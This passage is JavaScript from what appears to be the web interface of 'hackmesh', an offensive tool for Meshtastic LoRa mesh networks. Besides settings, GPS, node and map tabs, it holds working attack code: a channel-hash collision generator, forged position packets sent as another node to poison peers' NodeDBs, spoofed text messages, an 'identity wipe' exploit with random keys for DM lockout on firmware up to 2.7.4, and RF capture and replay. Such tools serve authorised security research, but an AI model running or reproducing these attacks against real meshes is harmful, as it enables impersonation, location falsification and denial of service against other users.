      el("button", { class: "btn", onclick: () => { const id = store.keys.reduce((m, k) => Math.max(m, k.id), 0) + 1; store.keys = [...store.keys, { id, name: "key" + id, psk: b64dec("AQ==") }]; } }, "+ key"),
      el("button", { class: "btn go", onclick: saveKeys }, "save keys"),
      el("span", { class: () => sv.keys.includes("✓") ? "dim" : "warn" }, () => sv.keys),
    ]),
  ]);
}

function channelsSection() {
  return el("div", {}, () => [
    ...store.channels.map((c, i) => el("div", { class: "keyrow" }, [
      el("input", { class: "keyin nm", maxlength: "15", spellcheck: "false", value: c.name, placeholder: "name", onchange: (e) => updAt("channels", i, { name: e.target.value }) }),
      el("input", { class: "keyin sm", maxlength: "4", spellcheck: "false", value: "0x" + hx(c.hash, 2), placeholder: "hash", onchange: (e) => { const v = numFromHex(e.target.value); if (v !== null) updAt("channels", i, { hash: v & 0xff }); } }),
      el("button", { class: "btn", title: "compute hash from name + key", onclick: () => {
        const k = store.keys.find((x) => x.id === c.key_id);
        try { updAt("channels", i, { hash: channelHash(c.name, k ? b64enc(k.psk) : "AQ==") }); sv.channels = ""; }
        catch (err) { sv.channels = "hash: " + err.message; } // channelHash throws on a bad key length
      } }, "⚙"),
      el("select", { class: "keyin sm", value: String(c.key_id), onchange: (e) => updAt("channels", i, { key_id: +e.target.value }) },
        store.keys.map((k) => el("option", { value: String(k.id) }, k.name || "#" + k.id))),
      el("button", { class: "btn", onclick: () => (store.channels = store.channels.filter((_, j) => j !== i)) }, "✕"),
    ])),
    el("div", { class: "keyrow" }, [
      el("button", { class: "btn", onclick: () => (store.channels = [...store.channels, { name: "ch" + store.channels.length, hash: 8, key_id: store.keys[0]?.id || 1 }]) }, "+ channel"),
      el("button", { class: "btn go", onclick: saveChannels }, "save channels"),
      el("span", { class: () => sv.channels.includes("✓") ? "dim" : "warn" }, () => sv.channels),
    ]),
  ]);
}

function networkingTab() {
  const modes = [["0", "AP only"], ["2", "AP + join network"], ["1", "join only"]];
  return el("div", { class: "settings" }, [
    el("div", { class: "section-title" }, "NETWORK STATUS"),
    el("div", {}, () => statusGrid()),

    el("div", { class: "section-title" }, "WIFI CONFIG"),
    el("div", { class: "keyrow" }, [
      el("span", { class: "keylbl" }, "mode"),
      el("select", { class: "keyin", value: () => String(net.mode), onchange: (e) => (net.mode = +e.target.value) },
        modes.map(([v, l]) => el("option", { value: v }, l))),
    ]),
    el("div", { class: "keyrow" }, [el("span", { class: "keylbl" }, "AP SSID"), el("input", { class: "keyin", maxlength: "31", spellcheck: "false", bind: [net, "ap_ssid"] })]),
    el("div", { class: "keyrow" }, [el("span", { class: "keylbl" }, "AP pass"), el("input", { class: "keyin", maxlength: "63", spellcheck: "false", bind: [net, "ap_pass"] })]),
    el("div", { class: "keyrow" }, [el("span", { class: "keylbl" }, "join SSID"), el("input", { class: "keyin", maxlength: "31", spellcheck: "false", bind: [net, "sta_ssid"] })]),
    el("div", { class: "keyrow" }, [
      el("span", { class: "keylbl" }, "scan"),
      el("button", { class: "btn", onclick: scanWifi }, () => (net.scanning ? "scanning…" : "scan for networks")),
    ]),
    el("div", {}, () => {
      if (net.scanErr) return el("p", { class: "warn" }, net.scanErr);
      if (net.scanning && !net.scanResults.length) return el("p", { class: "todo" }, "// scanning…");
      if (!net.scanResults.length) return net.scanDone ? el("p", { class: "dim" }, "no networks found") : el("span", {});
      return el("div", {}, net.scanResults.map((n) =>
        el("div", { class: "keyrow", style: "cursor:pointer", onclick: () => (net.sta_ssid = n.ssid) }, [
          el("span", { class: "keylbl" }, n.ssid || "(hidden)"),
          el("span", { class: "keylbl", style: "text-align:right;opacity:.6" }, n.rssi + " dBm"),
        ])));
    }),
    el("div", { class: "keyrow" }, [el("span", { class: "keylbl" }, "join pass"), el("input", { class: "keyin", type: "password", maxlength: "63", spellcheck: "false", bind: [net, "sta_pass"] })]),
    el("div", { class: "keyrow" }, [
      el("button", { class: "btn", onclick: saveWifi }, () => (net.saved ? "saved ✓ (applying…)" : "save & apply")),
      el("span", { class: "warn" }, () => net.err),
    ]),
    el("p", { class: "todo" }, "// STA-join failure falls back to AP — you won't get locked out"),
  ]);
}

function settingsTab() {
  return el("div", { class: "settings" }, [
    el("div", { class: "section-title" }, "MODE"),
    el("label", { class: "keyrow", title: "Advanced shows raw channel hash + key on attack/tool pages; Simplified hides them (the channel dropdown is enough)" }, [
      el("input", { type: "checkbox", checked: () => pref.advanced, onchange: (e) => setAdvanced(e.target.checked) }),
      el("span", { class: "keylbl" }, "Advanced mode (show channel hash + key)"),
    ]),
    el("div", { class: "section-title" }, "RADIO"),
    el("div", { class: "keyrow" }, [
      el("span", { class: "keylbl" }, "region"),
      el("select", { class: "keyin", value: () => String(ui.region ?? 0), onchange: (e) => (ui.region = +e.target.value) },
        REGIONS.map((n, i) => el("option", { value: String(i) }, n))),
    ]),
    el("div", { class: "keyrow" }, [
      el("span", { class: "keylbl" }, "preset"),
      el("select", { class: "keyin", value: () => String(ui.modem ?? 0), onchange: (e) => (ui.modem = +e.target.value) },
        MODEMS.map((n, i) => el("option", { value: String(i) }, n))),
    ]),
    el("div", { class: "keyrow" }, [
      el("button", { class: "btn", onclick: saveRadio }, "apply radio"),
      el("span", { class: () => sv.radio.includes("✓") ? "dim" : "warn" }, () => sv.radio),
    ]),

    el("div", { class: "section-title" }, "KEYS"),
    keysSection(),
    el("div", { class: "section-title" }, "CHANNELS"),
    channelsSection(),
  ]);
}

// --- GPS & RTC ---------------------------------------------------------------
let timePushed = false;
// Seed the device clock from the browser once per page load (browser-on-connect).
// Once-only so a WS reconnect can't clobber a manual correction.
function pushBrowserTime() {
  if (timePushed) return;
  timePushed = true;
  const tz = -new Date().getTimezoneOffset();
  api.setTime({ epoch: Math.floor(Date.now() / 1000), tz_offset_min: tz, set_clock: true, set_tz: true }).catch(() => {});
}
async function syncBrowser() {
  const tz = -new Date().getTimezoneOffset();
  try {
    await api.setTime({ epoch: Math.floor(Date.now() / 1000), tz_offset_min: tz, set_clock: true, set_tz: true });
    timeform.status = "clock set from browser ✓";
    setTimeout(() => (timeform.status = ""), 2500);
  } catch (e) { timeform.status = "set failed: " + (e && e.message ? e.message : e); }
}
async function applyManualTime() {
  if (!timeform.dt) { timeform.status = "pick a date/time first"; return; }
  const tz = parseInt(timeform.tz, 10) || 0;
  const wallMs = Date.parse(timeform.dt + ":00Z"); // datetime-local read as device-LOCAL wall time
  if (isNaN(wallMs)) { timeform.status = "bad date/time"; return; }
  const epoch = Math.floor(wallMs / 1000) - tz * 60; // local = utc + tz  ->  utc = local - tz
  try {
    await api.setTime({ epoch, tz_offset_min: tz, set_clock: true, set_tz: true });
    timeform.status = "clock set ✓";
    setTimeout(() => (timeform.status = ""), 2500);
  } catch (e) { timeform.status = "set failed: " + (e && e.message ? e.message : e); }
}
const isoShort = (ms) => new Date(ms).toISOString().replace("T", " ").replace(/\..+/, "");
const fmtUtc = (e) => (e ? isoShort(e * 1000) + " UTC" : "—");
const fmtLocal = (e, tz) => (e ? isoShort((e + tz * 60) * 1000) : "—");
const tzLabel = (tz) => { const a = Math.abs(tz); return `UTC${tz < 0 ? "-" : "+"}${String((a / 60) | 0).padStart(2, "0")}:${String(a % 60).padStart(2, "0")}`; };
const grid = (rows) => el("div", { class: "netgrid" }, rows.flatMap(([k, v]) => [el("div", { class: "ng-k" }, k), el("div", {}, v)]));

function gpsRtcTab() {
  return el("div", { class: "settings" }, [
    el("div", { class: "section-title" }, "GPS"),
    el("div", {}, () => grid([
      ["module", gps.present ? "present" : "absent"],
      ["fix", gps.fix ? "yes" : "no"],
      ["satellites", String(gps.sats)],
      ["latitude", gps.fix ? gps.lat.toFixed(6) : "—"],
      ["longitude", gps.fix ? gps.lon.toFixed(6) : "—"],
      ["GPS UTC time", gps.timeValid ? "valid" : "—"],
    ])),
    el("div", { class: "section-title" }, "RTC / CLOCK"),
    el("div", {}, () => grid([
      ["RTC chip", gps.rtcPresent ? "present" : "absent"],
      ["device UTC", fmtUtc(gps.epoch)],
      ["device local", gps.epoch ? fmtLocal(gps.epoch, gps.tz) + "  " + tzLabel(gps.tz) : "—"],
    ])),
    el("div", { class: "section-title" }, "CORRECT"),
    el("div", { class: "keyrow" }, [el("span", { class: "keylbl" }, "date/time (local)"), el("input", { class: "keyin", type: "datetime-local", bind: [timeform, "dt"] })]),
    el("div", { class: "keyrow" }, [el("span", { class: "keylbl" }, "tz offset (min)"), el("input", { class: "keyin", type: "number", bind: [timeform, "tz"] })]),
    el("div", { class: "keyrow" }, [
      el("button", { class: "btn go", onclick: applyManualTime }, "set clock + tz"),
      el("button", { class: "btn", onclick: syncBrowser }, "sync from browser"),
    ]),
    el("p", { class: "todo" }, () => timeform.status || "—"),
  ]);
}

// Trigger a client-side file download from a string.
function downloadFile(name, mime, text) {
  const url = URL.createObjectURL(new Blob([text], { type: mime }));
  const a = document.createElement("a");
  a.href = url;
  a.download = name;
  document.body.appendChild(a);
  a.click();
  a.remove();
  setTimeout(() => URL.revokeObjectURL(url), 1000);
}

// Export a GPX of every packet heard FROM a node, each waypoint placed at the
// RECEIVER's location when the packet was heard (the frame geotag) and tagged
// with RSSI — i.e. a signal/coverage map of where you heard that node and how
// strong. Points without a GPS fix are skipped.
function exportNodeGpx(nodeId) {
  const nid = nodeId >>> 0;
  const pts = ui.packets.filter(
    (p) => p.hdr && p.hdr.ok && (p.hdr.from >>> 0) === nid && p.lat && p.lon
  );
  const esc = (s) => String(s).replace(/[<&>]/g, (c) => ({ "<": "&lt;", ">": "&gt;", "&": "&amp;" }[c]));
  const ids = nodeIdStr(nid);
  const title = nodeLabel(nid);
  const wpts = pts.map((p) => {
    const t = p.at ? new Date(p.at).toISOString() : null;
    return (
      `  <wpt lat="${p.lat.toFixed(7)}" lon="${p.lon.toFixed(7)}">\n` +
      (t ? `    <time>${t}</time>\n` : "") +
      `    <name>${p.rssi} dBm</name>\n` +
      `    <desc>rssi=${p.rssi}dBm snr=${(p.snr || 0).toFixed(1)}dB from=${ids}</desc>\n` +
      `    <extensions><hackmesh:rssi>${p.rssi}</hackmesh:rssi><hackmesh:snr>${(p.snr || 0).toFixed(1)}</hackmesh:snr></extensions>\n` +
      `  </wpt>`
    );
  });
  const gpx =
    `<?xml version="1.0" encoding="UTF-8"?>\n` +
    `<gpx version="1.1" creator="hackmesh" xmlns="http://www.topografix.com/GPX/1/1" xmlns:hackmesh="https://github.com/nemanjan00/meshtastic-is-dead">\n` +
    `  <metadata><name>${esc(title)} ${ids} — ${pts.length} heard packet(s) with fix</name></metadata>\n` +
    (wpts.length ? wpts.join("\n") + "\n" : "") +
    `</gpx>\n`;
  downloadFile(`hackmesh-${ids}.gpx`, "application/gpx+xml", gpx);
}

const ndb = state({ status: "" });
// Clears the DEVICE's NodeDB (RAM + SD); the empty set then comes back over the
// WS. Routes through the client api so it also works over USB serial.
async function clearNodeDb() {
  if (!confirm("Clear the device's NodeDB?\nEvery learned node is forgotten (RAM + SD).")) return;
  try {
    await api.nodedbClear();
    ndb.status = "cleared ✓";
    setTimeout(() => (ndb.status = ""), 2500);
  } catch (e) { ndb.status = "clear failed: " + (e && e.message ? e.message : e); }
}

function nodesTab() {
  const idHex = (id) => "!" + ((id >>> 0).toString(16).padStart(8, "0"));
  return el("div", { class: "settings" }, [
    el("div", { class: "section-title" }, () => { nodesMeta.rev; return `NODE DB (${Object.keys(nodes).length})`; }),
    el("div", {}, () => {
      nodesMeta.rev; // subscribe to changes (enumeration isn't per-key tracked)
      const ids = Object.keys(nodes);
      if (!ids.length) return el("p", { class: "dim" }, "no NodeInfo seen yet");
      return el("div", { class: "netgrid" }, ids.flatMap((id) => {
        const n = nodes[id];
        return [
          el("div", { class: "ng-k" }, idHex(+id)),
          el("div", {}, [
            el("span", {}, (n.short ? "[" + n.short + "] " : "") + (n.long || "")),
            el("button", {
              class: "btn",
              style: "float:right;padding:1px 7px",
              title: "export GPX of packets heard from this node (receiver location + RSSI)",
              onclick: () => exportNodeGpx(+id),
            }, "GPX"),
          ]),
        ];
      }));
    }),
    // Clears the DEVICE's NodeDB (RAM + SD); the empty set then comes back over
    // the WS. Clearing only the local view would refill on the next push.
    el("div", { class: "keyrow" }, [
      el("button", { class: "btn del", onclick: clearNodeDb }, "clear node db (device)"),
      el("span", { class: () => ndb.status.includes("✓") ? "dim" : "warn" }, () => ndb.status),
    ]),
  ]);
}

// Channel hash is one byte = xor(name) ⊕ xor(key). Craft a name that collides a
// target hash under a given key: fix the xor by appending 1–2 printable chars.
// channelHash(base+suffix,key) = channelHash(base,key) ^ xor(suffix). So any
// suffix whose byte-xor == delta collides with the target hash — there are many.
// A generator yields them lazily (1-, 2-, then 3-char printable suffixes) so the
// UI can paginate instead of returning a single result.
function* collisions(target, keyB64, base) {
  const delta = channelHash(base, keyB64) ^ (target & 0xff);
  if (delta === 0) yield base;                                       // base already matches
  if (delta >= 0x20 && delta <= 0x7e) yield base + String.fromCharCode(delta);  // 1 char
  for (let a = 0x20; a <= 0x7e; a++) {                               // 2 chars
    const b = a ^ delta;
    if (delta !== 0 && b >= 0x20 && b <= 0x7e) yield base + String.fromCharCode(a, b);
  }
  for (let a = 0x20; a <= 0x7e; a++)                                 // 3 chars — lots
    for (let b = 0x20; b <= 0x7e; b++) {
      const c = a ^ b ^ delta;
      if (c >= 0x20 && c <= 0x7e) yield base + String.fromCharCode(a, b, c);
    }
}
const coll = state({ target: "0x1f", key: "AQ==", base: "hackmesh", results: [], done: false, err: "" });
let collGen = null;  // live generator (not plain — kept out of state)
function collPage(n) {
  if (!collGen) return;
  const out = coll.results.slice();
  for (let i = 0; i < n; i++) {
    const r = collGen.next();
    if (r.done) { coll.done = true; break; }
    let h;
    try { h = channelHash(r.value, coll.key); }  // throws on a bad key length
    catch (e) { coll.err = e.message; coll.done = true; break; }
    out.push({ name: r.value, hash: h });
  }
  coll.results = out;  // reassign so the proxy sees the change
}
function collStart() {
  // Validate first: garbage hex must not silently become hash 0, and a bad key
  // makes channelHash throw (an uncaught throw here = dead button).
  if (!/^(0x)?[0-9a-fA-F]{1,2}$/.test(coll.target.trim())) { coll.err = "target hash: not hex (0xNN)"; coll.results = []; return; }
  try { channelHash(coll.base, coll.key); } catch (e) { coll.err = e.message; coll.results = []; return; }
  coll.err = "";
  collGen = collisions(parseInt(coll.target, 16) & 0xff, coll.key, coll.base);
  coll.results = [];
  coll.done = false;
  collPage(20);
}
function collisionTab() {
  return el("div", { class: "settings" }, [
    el("div", { class: "section-title" }, "CHANNEL COLLISION"),
    el("p", { class: "dim" }, "the header carries only a 1-byte channel hash (xor of name ⊕ key) — many names collide; generate names that all match a target channel"),
    el("div", { class: "keyrow" }, [el("span", { class: "keylbl" }, "target hash"), el("input", { class: "keyin", spellcheck: "false", bind: [coll, "target"] })]),
    el("div", { class: "keyrow" }, [el("span", { class: "keylbl" }, "key (b64)"), el("input", { class: "keyin", spellcheck: "false", bind: [coll, "key"] })]),
    el("div", { class: "keyrow" }, [el("span", { class: "keylbl" }, "base name"), el("input", { class: "keyin", spellcheck: "false", bind: [coll, "base"] })]),
    el("div", { class: "keyrow" }, [
      el("button", { class: "btn go", onclick: () => collStart() }, "find colliding names"),
      el("button", { class: "btn", onclick: () => collPage(20) }, () => coll.done ? "(no more)" : "more"),
    ]),
    el("p", { class: "warn" }, () => coll.err),
    el("div", { class: "netgrid" }, () => coll.results.flatMap((r) => [
      el("div", { class: "ng-k" }, "0x" + r.hash.toString(16).padStart(2, "0")),
      el("div", {}, JSON.stringify(r.name)),
    ])),
    el("p", { class: "dim" }, () => coll.results.length ? `${coll.results.length} name(s)${coll.done ? " (exhausted)" : ""}` : "—"),
  ]);
}

// <select> of configured channels -> onpick(hashHex, keyB64), prefilling both.
function channelPicker(onpick) {
  return el("select", { class: "keyin", onchange: (e) => {
    const c = store.channels[+e.target.value];
    if (!c) return; // "(custom)"
    const k = store.keys.find((x) => x.id === c.key_id);
    onpick("0x" + hx(c.hash & 0xff, 2), k && k.psk && k.psk.length ? b64enc(k.psk) : "AQ==");
  } }, () => [
    el("option", { value: "-1" }, "(custom)"),
    ...store.channels.map((c, i) => el("option", { value: String(i) }, c.name || "(unnamed)")),
  ]);
}

// Position spoof — craft a POSITION_APP as another node (from = spoofed) and TX.
const pos = state({ from: "", lat: "45.2500", lon: "19.8300", alt: "100", channel: "0x08", key: "AQ==", status: "" });
async function sendPosition() {
  const from = parseNodeId(pos.from);
  if (from == null) { pos.status = "need target id (hex)"; return; }
  const lat = parseFloat(pos.lat), lon = parseFloat(pos.lon);
  if (!Number.isFinite(lat) || lat < -90 || lat > 90) { pos.status = "latitude must be -90..90"; return; }
  if (!Number.isFinite(lon) || lon < -180 || lon > 180) { pos.status = "longitude must be -180..180"; return; }
  // validate the channel hash: garbage hex must not silently become channel 0
  if (!/^(0x)?[0-9a-fA-F]{1,2}$/.test(pos.channel.trim())) { pos.status = "channel hash: not hex (0xNN)"; return; }
  if (!confirm("Send a fake position as this node?\nPoisons its location in every peer's NodeDB. Only on a mesh you are authorized to test.")) return;
  const plain = encodeData({ portnum: "POSITION_APP", payload: {
    latitude_i: Math.round(lat * 1e7),
    longitude_i: Math.round(lon * 1e7),
    altitude: parseInt(pos.alt, 10) || 0,
    time: Math.floor(Date.now() / 1000),
  } });
  const id = (Math.random() * 0x100000000) >>> 0;
  try {
    const ct = await encrypt(plain, { id, from }, pos.key);
    const pkt = new Uint8Array(16 + ct.length);
    const dv = new DataView(pkt.buffer);
    dv.setUint32(0, 0xffffffff, true);  // to = broadcast
    dv.setUint32(4, from, true);        // from = spoofed target
    dv.setUint32(8, id, true);          // id
    pkt[12] = 0x63;                     // flags: hop_limit 3, hop_start 3
    pkt[13] = (parseInt(pos.channel, 16) & 0xff);  // channel hash (validated hex above)
    pkt.set(ct, 16);
    await api.tx(pkt);
    pos.status = `sent ${pkt.length} B ✓`;
  } catch (e) { pos.status = "failed: " + (e.message || e); }
}
function positionTab() {
  const row = (label, key, ph) => el("div", { class: "keyrow" }, [
    el("span", { class: "keylbl" }, label),
    el("input", { class: "keyin", spellcheck: "false", placeholder: ph || "", bind: [pos, key] }),
  ]);
  return el("div", { class: "settings" }, [
    el("div", { class: "section-title" }, "POSITION SPOOF"),
    el("p", { class: "dim" }, "send a fake POSITION_APP as another node — poisons its location in every peer's NodeDB (works cross-channel via any bridge)"),
    nodeCombo(pos, "from", {
      label: "spoof id from node db", rowClass: "keyrow", inputClass: "keyin",
      onPick: (hex, info) => {  // also prefill the channel + key this node talks on
        if (info && info.channel != null) pos.channel = "0x" + info.channel.toString(16).padStart(2, "0");
        if (info && info.key) pos.key = info.key;
      },
    }),
    row("target id (hex)", "from", "e.g. da56f678"),
    row("latitude", "lat"), row("longitude", "lon"), row("altitude (m)", "alt"),
    el("button", { class: "btn", onclick: () => { pos.lat = (Math.random() * 180 - 90).toFixed(4); pos.lon = (Math.random() * 360 - 180).toFixed(4); } }, "randomize location"),
    el("div", { class: "keyrow" }, [el("span", { class: "keylbl" }, "channel"), channelPicker((ch, key) => { pos.channel = ch; pos.key = key; })]),
    when(() => pref.advanced, () => el("div", {}, [row("channel hash (hex)", "channel"), row("key (base64)", "key")])),
    el("button", { class: "btn go", onclick: sendPosition }, "send position"),
    el("p", { class: "todo" }, () => pos.status || "—"),
  ]);
}

// Impersonate — send a TEXT_MESSAGE_APP spoofed as a chosen node on a chosen
// channel (crafted client-side, TX'd via /api/tx). Wipe mode sends a NodeInfo
// from the victim's OWN id with a foreign macaddr instead (forced-renumber
// identity wipe, fw <= 2.7.4 — see docs/impersonate.md).
const imp = state({ from: "", to: "", text: "hello mesh", channel: "0x08", key: "AQ==", wipe: false, status: "" });
async function sendImpersonate() {
  const from = parseNodeId(imp.from);
  if (from == null) { imp.status = "need spoof id (hex) — pick a node"; return; }
  if (!imp.wipe && !imp.text) { imp.status = "empty message"; return; }
  // empty "to" = broadcast; a non-empty typo must not silently become a DM to id 0.
  let to = 0xffffffff;
  if (imp.to) { const t = parseNodeId(imp.to); if (t == null) { imp.status = "'to' is not hex (leave blank for broadcast)"; return; } to = t; }
  // validate the channel hash: garbage hex must not silently become channel 0
  if (!/^(0x)?[0-9a-fA-F]{1,2}$/.test(imp.channel.trim())) { imp.status = "channel hash: not hex (0xNN)"; return; }
  if (imp.wipe && !confirm("Wipe the victim's NodeDB identity?\nSends a NodeInfo AS the victim with a foreign MAC — on fw ≤ 2.7.4 the victim is renumbered on reboot. Only on a mesh you are authorized to test.")) return;
  const plain = imp.wipe
    ? encodeData({ portnum: "NODEINFO_APP", payload: {
        id: "!" + from.toString(16).padStart(8, "0"),
        long_name: "Meshtastic 0000", short_name: "0000",
        macaddr: btoa(String.fromCharCode(...crypto.getRandomValues(new Uint8Array(6)))),
        public_key: btoa(String.fromCharCode(...crypto.getRandomValues(new Uint8Array(32)))),  // DM-lockout poison
        hw_model: "HELTEC_V3" } })
    : encodeData({ portnum: "TEXT_MESSAGE_APP", payload: imp.text });
  const id = (Math.random() * 0x100000000) >>> 0;
  try {
    const ct = await encrypt(plain, { id, from }, imp.key);
    const pkt = new Uint8Array(16 + ct.length);
    const dv = new DataView(pkt.buffer);
    dv.setUint32(0, to, true);    // to (broadcast unless set)
    dv.setUint32(4, from, true);  // from = spoofed node
    dv.setUint32(8, id, true);
    pkt[12] = 0x63;               // flags: hop_limit 3, hop_start 3
    pkt[13] = (parseInt(imp.channel, 16) & 0xff);  // channel hash (validated hex above)
    pkt.set(ct, 16);
    await api.tx(pkt);
    imp.status = `sent ${pkt.length} B ✓`;
  } catch (e) { imp.status = "failed: " + (e.message || e); }
}
function impersonateTab() {
  const row = (label, key, ph) => el("div", { class: "keyrow" }, [
    el("span", { class: "keylbl" }, label),
    el("input", { class: "keyin", spellcheck: "false", placeholder: ph || "", bind: [imp, key] }),
  ]);
  return el("div", { class: "settings" }, [
    el("div", { class: "section-title" }, "IMPERSONATE"),
    el("p", { class: "dim" }, "send a text message spoofed as another node on a chosen channel — appears to come from that node in every peer's client"),
    nodeCombo(imp, "from", {
      label: "spoof id from node db", rowClass: "keyrow", inputClass: "keyin",
      onPick: (hex, info) => {  // also prefill the channel + key this node talks on
        if (info && info.channel != null) imp.channel = "0x" + info.channel.toString(16).padStart(2, "0");
        if (info && info.key) imp.key = info.key;
      },
    }),
    row("spoof id (hex)", "from", "e.g. da56f678"),
    row("to (hex, blank = bcast)", "to", "broadcast"),
    el("div", { class: "keyrow" }, [el("span", { class: "keylbl" }, "channel"), channelPicker((ch, key) => { imp.channel = ch; imp.key = key; })]),
    when(() => pref.advanced, () => el("div", {}, [row("channel hash (hex)", "channel"), row("key (base64)", "key")])),
    el("div", { class: "keyrow" }, [el("span", { class: "keylbl" }, "message"), el("input", { class: "keyin", spellcheck: "false", bind: [imp, "text"] })]),
    el("label", { class: "keyrow", title: "send a NodeInfo AS the victim with a random foreign MAC — on fw <= 2.7.4 the victim's own db takes it, and pickNewNodeNum() renumbers it on next reboot (chain with a crash vector to force the reboot). Fixed in v2.7.5" }, [
      el("input", { type: "checkbox", bind: [imp, "wipe"] }),
      el("span", { class: "keylbl" }, "identity wipe (NodeInfo, fw≤2.7.4)"),
    ]),
    el("button", { class: "btn go", onclick: sendImpersonate }, "send message"),
    el("p", { class: "todo" }, () => imp.status || "—"),
  ]);
}

const TOOLS = [nodeBlastTool, trkillTool, chatTool, covertTool, ghostAckTool, routePoisonTool, squatTool];

// microSD: RF capture/replay + format. Works over WiFi (HTTP) and USB serial —
// api.getSd()/sdCapture/sdReplay/sdFormat route through the active transport, and
// the device broadcasts sd_status on change so this stays live.
async function refreshSd() { try { applySd(await api.getSd()); } catch { /* offline */ } }
// One wrapper for the SD actions: surface a failure as text instead of an
// unhandled rejection, then re-pull status either way.
async function sdRun(what, fn, delay = 300) {
  try { await fn(); sd.err = ""; }
  catch (e) { sd.err = what + " failed: " + (e && e.message ? e.message : e); }
  setTimeout(refreshSd, delay);
}
async function sdToggleCapture() { await sdRun("capture", () => api.sdCapture(!sd.capturing)); }
async function sdDoReplay(name) {
  if (!name && !sd.captures.length) { sd.err = "no captures yet"; return; }
  await sdRun("replay", () => api.sdReplay(name));
}
// Load = inject the capture into the bus as RX (feeds the analyzer/decode/history)
// without re-TXing on-air. Same transport routing (HTTP + serial) as replay.
async function sdDoLoad(name) {
  if (!name && !sd.captures.length) { sd.err = "no captures yet"; return; }
  await sdRun("load", () => api.sdLoad(name));
}
async function sdDoFormat() {
  if (!confirm("Format the microSD? This erases all captures.")) return;
  await sdRun("format", () => api.sdFormat(), 600);
}
function microsdTab() {
  refreshSd();
  return el("div", { class: "settings" }, [
    el("div", { class: "section-title" }, "MICROSD"),
    el("p", { class: "dim" }, () => !sd.present ? "no card mounted"
      : sd.capturing ? "● capturing RF to card" : sd.replaying ? "● playing back capture" : "card ready"),
    el("div", { class: "keyrow" }, [
      el("span", { class: "keylbl" }, "status"),
      el("span", {}, () => sd.present ? `${sd.count} frames` + (sd.last ? ` · last: ${sd.last}` : "") : "—"),
    ]),
    el("div", { class: "blast-row" }, [
      el("button", { class: () => "btn go" + (sd.capturing ? " on" : ""), onclick: sdToggleCapture },
        () => (sd.capturing ? "stop capture" : "start capture")),
      el("button", { class: "btn", disabled: () => !sd.captures.length, onclick: () => sdDoLoad(""), title: "inject last capture into the analyzer as RX (no on-air TX)" }, "load last (RX)"),
      el("button", { class: "btn", disabled: () => !sd.captures.length, onclick: () => sdDoReplay(""), title: "re-transmit last capture on-air" }, "replay last (TX)"),
      el("button", { class: "btn", onclick: refreshSd, title: "refresh" }, "↻"),
      el("button", { class: "btn del", onclick: sdDoFormat }, "format"),
    ]),
    el("p", { class: "warn" }, () => sd.err),
    el("div", { class: "section-title" }, "CAPTURES"),
    // reactive child must be a direct arg of an el(), not an array element (qrp
    // stringifies a bare function found inside a children array).
    el("div", {}, () => sd.captures.length
      ? el("div", {}, sd.captures.map((n) => el("div", { class: "keyrow" }, [
          el("span", { class: "keylbl", style: "min-width:12rem" }, n),
          el("button", { class: "btn xs", onclick: () => sdDoLoad(n), title: "load as RX (analyze, no TX)" }, "load"),
          el("button", { class: "btn xs", onclick: () => sdDoReplay(n), title: "re-TX on-air" }, "replay"),
        ])))
      : el("p", { class: "dim" }, "no captures")),
  ]);
}

// --- map tab: geotagged RX points + decoded Position nodes on OpenStreetMap ----
// Online-only: Leaflet + OSM tiles lazy-load from a CDN. The device-served page has
// no internet so it degrades to a "needs internet" note; the hosted/WiFi-STA page
// gets the real map. No offline basemap (deliberate — per the design decision).
let leafletP = null;
function loadLeaflet() {
  if (window.L) return Promise.resolve(window.L);
  if (leafletP) return leafletP;
  leafletP = new Promise((resolve, reject) => {
    if (typeof navigator !== "undefined" && navigator.onLine === false) { leafletP = null; reject(new Error("offline")); return; }
    const css = document.createElement("link");
    css.rel = "stylesheet";
    css.href = "https://cdnjs.cloudflare.com/ajax/libs/leaflet/1.9.4/leaflet.min.css";
    document.head.appendChild(css);
    const s = document.createElement("script");
    s.src = "https://cdnjs.cloudflare.com/ajax/libs/leaflet/1.9.4/leaflet.min.js";
    s.onload = () => resolve(window.L);
    s.onerror = () => { leafletP = null; reject(new Error("CDN blocked / offline")); };
    document.head.appendChild(s);
  });
  return leafletP;
}
const mapState = state({ status: "", ready: false });
let lmap = null, lRx = null, lPos = null, lContainer = null;
function mapCollect() {
  const rx = [], pos = [];
  for (const p of ui.packets) {
    if (p.lat && p.lon) rx.push(p);  // RX geotag: where the device heard this frame
    const d = dec[p.id];
    if (d && d.mode === "schema" && d.data && d.data.portnum === "POSITION_APP" && d.data.payload) {
      const la = d.data.payload.latitude_i, lo = d.data.payload.longitude_i;
      if (la && lo) pos.push({ lat: la / 1e7, lon: lo / 1e7, from: p.hdr && p.hdr.ok ? p.hdr.from : 0 });
    }
  }
  return { rx, pos };
}
function mapRedraw(fit) {
  if (!lmap || !window.L) return;
  const L = window.L, { rx, pos } = mapCollect(), b = [];
  lRx.clearLayers(); lPos.clearLayers();
  for (const p of rx) {
    L.circleMarker([p.lat, p.lon], { radius: 4, weight: 1, color: p.direction === 2 ? "#ffb86c" : "#50fa7b", fillOpacity: 0.6 })
      .bindPopup((DIR[p.direction] || "?") + " " + p.rssi + "dBm")
      .on("click", () => { ui.selectedId = p.id; })
      .addTo(lRx);
    b.push([p.lat, p.lon]);
  }
  for (const q of pos) {
    L.circleMarker([q.lat, q.lon], { radius: 7, weight: 2, color: "#bd93f9", fillColor: "#bd93f9", fillOpacity: 0.85 })
      .bindPopup(nodeLabel(q.from) + " (position)")
      .addTo(lPos);
    b.push([q.lat, q.lon]);
  }
  if (fit && b.length) lmap.fitBounds(b, { maxZoom: 16, padding: [30, 30] });  // fit only on open/refresh, not every packet
  mapState.status = rx.length + " geotagged · " + pos.length + " positions";
}
function mapInit() {
  loadLeaflet().then((L) => {
    if (lmap) { lmap.invalidateSize(); mapRedraw(true); return; }  // returning to the tab: recompute size
    lmap = L.map(lContainer).setView([45.2517, 19.8369], 12);  // Novi Sad (BalCCon) until points arrive
    L.tileLayer("https://tile.openstreetmap.org/{z}/{x}/{y}.png", { maxZoom: 19, attribution: "© OpenStreetMap" }).addTo(lmap);
    lRx = L.layerGroup().addTo(lmap); lPos = L.layerGroup().addTo(lmap);
    mapState.ready = true;
    mapRedraw(true);
  }).catch((e) => { mapState.status = "map needs internet (" + (e && e.message ? e.message : e) + ")"; });
}
function mapTab() {
  if (!lContainer) lContainer = el("div", { class: "mapview" });  // stable Leaflet host across tab switches
  setTimeout(mapInit, 0);  // init (or resize) once the container is in the DOM
  return el("div", {}, [
    el("div", { class: "ana-head" }, [
      el("div", { class: "section-title" }, "MAP"),
